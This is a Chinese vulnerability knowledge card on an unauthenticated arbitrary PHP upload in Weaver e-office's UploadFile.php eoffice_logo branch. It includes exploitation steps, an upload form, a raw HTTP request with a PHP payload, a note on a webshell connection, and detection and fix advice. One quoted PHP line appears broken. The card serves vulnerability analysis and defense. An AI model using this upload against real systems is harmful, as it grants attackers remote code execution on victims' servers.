---
id: web-generic-file-upload-weaver-eoffice-uploadfile-logo-arbitrary-file-upload
title: 泛微 e-office UploadFile.php 前台 eoffice_logo 分支缺白名单：文件名拼接 logo-eoffice 后缀任意上传 PHP 落盘
type: scenario
domain: web
path: web/generic/file-upload
technique: weaver-eoffice-uploadfile-eoffice-logo-arbitrary-upload
aliases:
- 泛微 e-office 前台任意文件上传
- UploadFile.php uploadPicture eoffice_logo
- logo-eoffice.php 上传
- 某office前台任意文件上传
tags:
- php
- file-upload
- arbitrary-file-upload
- webshell
- rce
- weaver
- eoffice
- unauth
- windows
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V860
  verified_at: '2026-11-16T12:43:31+08:00'
  notes: 已对照原文10069全文与10张截图核对：入口 general/index/UploadFile.php?m=uploadPicture&uploadType=eoffice_logo，m 动态调方法、uploadType 取  分支；eoffice_logo 分支无 in_array 扩展名白名单（img/03/05），login_logo/login_bg/theme 分支有白名单（img/01/02/04）；落盘 ['DOCUMENT_ROOT']./images/logo/logo-eoffice.<ext> 并写 sys_para SYS_LOGO 后回显文件名；PoC 表单字段 Filedata、filename=1.php 与 img/06 抓包一致，响应 logo-eoffice.php 与 img/07/08 一致；哥斯拉 PhpDynamicPayload 连接回显 CurrentUser SYSTEM 与 img/09/10 一致。修改记录：给 theme 分支白名单表述加『按本文所测版本』限定并交叉链接 theme 卡（V859 指出其他版本 theme 分支同样缺校验），原理一致。核查重复：prompt 提到的旧卡 web-generic-file-upload-weaver-eoffice-uploadfile-logo-arbitrary-upload 全库不存在（knowledge/rejected/dup-scan 均无），不构成同链双卡；唯一同族卡为 theme 分支卡（上传目录 themes/md5 文件名/需读响应取文件名），双方 cards.json 与 V859 均判定为不同 uploadType 分支非重复，保留双卡。原文未给受影响版本区间（测试环境 Windows+Apache 2.0.47+PHP 5.2.5 仅目标环境），未设 affected_versions；原文未提 CVE。未验证点：PoC 未在本机复现。
---

## 一句话结论

泛微 e-office 的 `/general/index/UploadFile.php?m=uploadPicture&uploadType=eoffice_logo` 前台接口中，`eoffice_logo` 分支未像同文件其他分支那样做扩展名白名单校验，直接把上传原文件名的扩展名拼到 `logo-eoffice` 之后落盘到 web 根目录 `images/logo/`，可上传 `logo-eoffice.php` 等可执行文件换取未授权 RCE。

## 原理

`UploadFile.php` 用 `$_GET['m']` 动态调用上传类的方法（如 `m=uploadPicture`），上传方法从 `$_REQUEST['uploadType']` 取分支类型。同一文件中（按本文所测版本）`login_logo`、`login_bg`、`theme` 等分支都会执行：

```php
if ( !in_array( strtolower( $ext ), array( ".jpg", ".jpeg", ".png", ".gif" ) ) )
{
        echo 3;
        exit();
}
```

但 `$uploadType == "eoffice_logo"` 分支完全没有该白名单校验，直接：

```php
$targetPath = $_SERVER['DOCUMENT_ROOT']."/images/logo/";
$ext = $_FILES['Filedata']['name']( $_FILES['Filedata']['name'] );   // 取上传文件名中的扩展名
$_targetFile = "logo-eoffice".$ext;
$targetFile = str_replace( "//", "/", $targetPath )."/".$_targetFile;
if ( move_uploaded_file( $tempFile, $targetFile ) )
```

即落地文件名固定为 `logo-eoffice` + 上传者指定扩展名，路径固定在可被 web 直接访问的 `images/logo/` 下；扩展名不校验，`.php` 原样保留。上传成功后还会把文件名写入 `sys_para` 的 `SYS_LOGO`/`SYS_LOGO_TYPE` 参数并回显文件名（如 `logo-eoffice.php`），便于确认落地成功。

成立的关键是两点：接口前台未授权可达（`general/index/UploadFile.php` 无需登录）；分支选择参数 `uploadType` 来自请求且 `eoffice_logo` 分支漏掉了同文件其他分支都有的扩展名白名单。

## 触发条件

- 目标为存在该 `UploadFile.php` 的泛微 e-office 版本（文中测试环境为 Windows + Apache + PHP 5.2.5）；
- `general/index/` 目录可直接访问，接口无需认证；
- 服务器对 `images/logo/` 下文件按脚本解析（PHP handler 覆盖该目录，默认即成立）。

## 利用步骤

1. 确认 `/general/index/UploadFile.php?m=uploadPicture&uploadType=eoffice_logo` 可访问。
2. 构造 multipart 表单上传，文件字段名必须为 `Filedata`，文件名取 `1.php`（或任意 `*.php`），内容为 PHP 代码。
3. 服务端落盘为 `images/logo/logo-eoffice.php`，响应体回显该文件名。
4. 直接访问 `http://target/images/logo/logo-eoffice.php` 执行代码。

## PoC

最小表单：

```html
<form action="http://target/general/index/UploadFile.php?m=uploadPicture&uploadType=eoffice_logo"
      method="post" enctype="multipart/form-data">
  <input type="file" name="Filedata">
  <input type="submit" value="Upload">
</form>
```

抓包确认请求体形如：

```
POST /general/index/UploadFile.php?m=uploadPicture&uploadType=eoffice_logo HTTP/1.1
Content-Type: multipart/form-data; boundary=...

--boundary
Content-Disposition: form-data; name="Filedata"; filename="1.php"
Content-Type: image/jpeg

<?php phpinfo();?>
--boundary--
```

响应 `logo-eoffice.php` 后访问 `/images/logo/logo-eoffice.php`。原文在 Windows 环境用哥斯拉 PhpDynamicPayload 连接成功，回显 `CurrentUser: SYSTEM`（Apache 以服务账号运行所致，非漏洞本身提权）。

## 变体与关联

- 按本文截图版本，同文件 `login_logo`、`login_bg`、`theme` 分支逻辑相同但都有 `.jpg/.jpeg/.png/.gif` 白名单（`in_array(strtolower($ext))`），只有 `eoffice_logo` 缺失校验；另有解包源码分析显示部分版本 `theme` 分支同样缺校验（见 [[web-generic-file-upload-weaver-eoffice-theme-arbitrary-upload-md5-filename]]），分支校验随版本而异，同类产品审计时应逐个 uploadType 分支比对过滤差异并核对目标版本代码。
- 文件名前缀固定 `logo-eoffice`，可用默认路径直接访问；若 `images/logo/` 已存在同名文件会覆盖。
- 与库内泛微 e-office10 welink-move + lang 文件包含链（web-generic-file-upload-weaver-eoffice10-welink-move-php-lang-include-rce）为不同版本、不同入口的不同漏洞：本卡为旧版 e-office 前台直传并直接解析。

## 检测与防御

- 升级 e-office 至官方修复版本；无法升级时在 WAF/网关拦截 `general/index/UploadFile.php` 的 `uploadType=eoffice_logo` 外部请求，或限制 `uploadType` 白名单。
- 修复：`eoffice_logo` 分支补上与其它分支一致的扩展名白名单，并强制重命名/校验内容类型，落盘目录禁止脚本解析。
- 检测：审计访问日志中 `UploadFile.php?m=uploadPicture&uploadType=eoffice_logo` 的 POST 及随后的 `/images/logo/logo-eoffice.php` 访问；排查 `images/logo/` 下非图片扩展名文件。
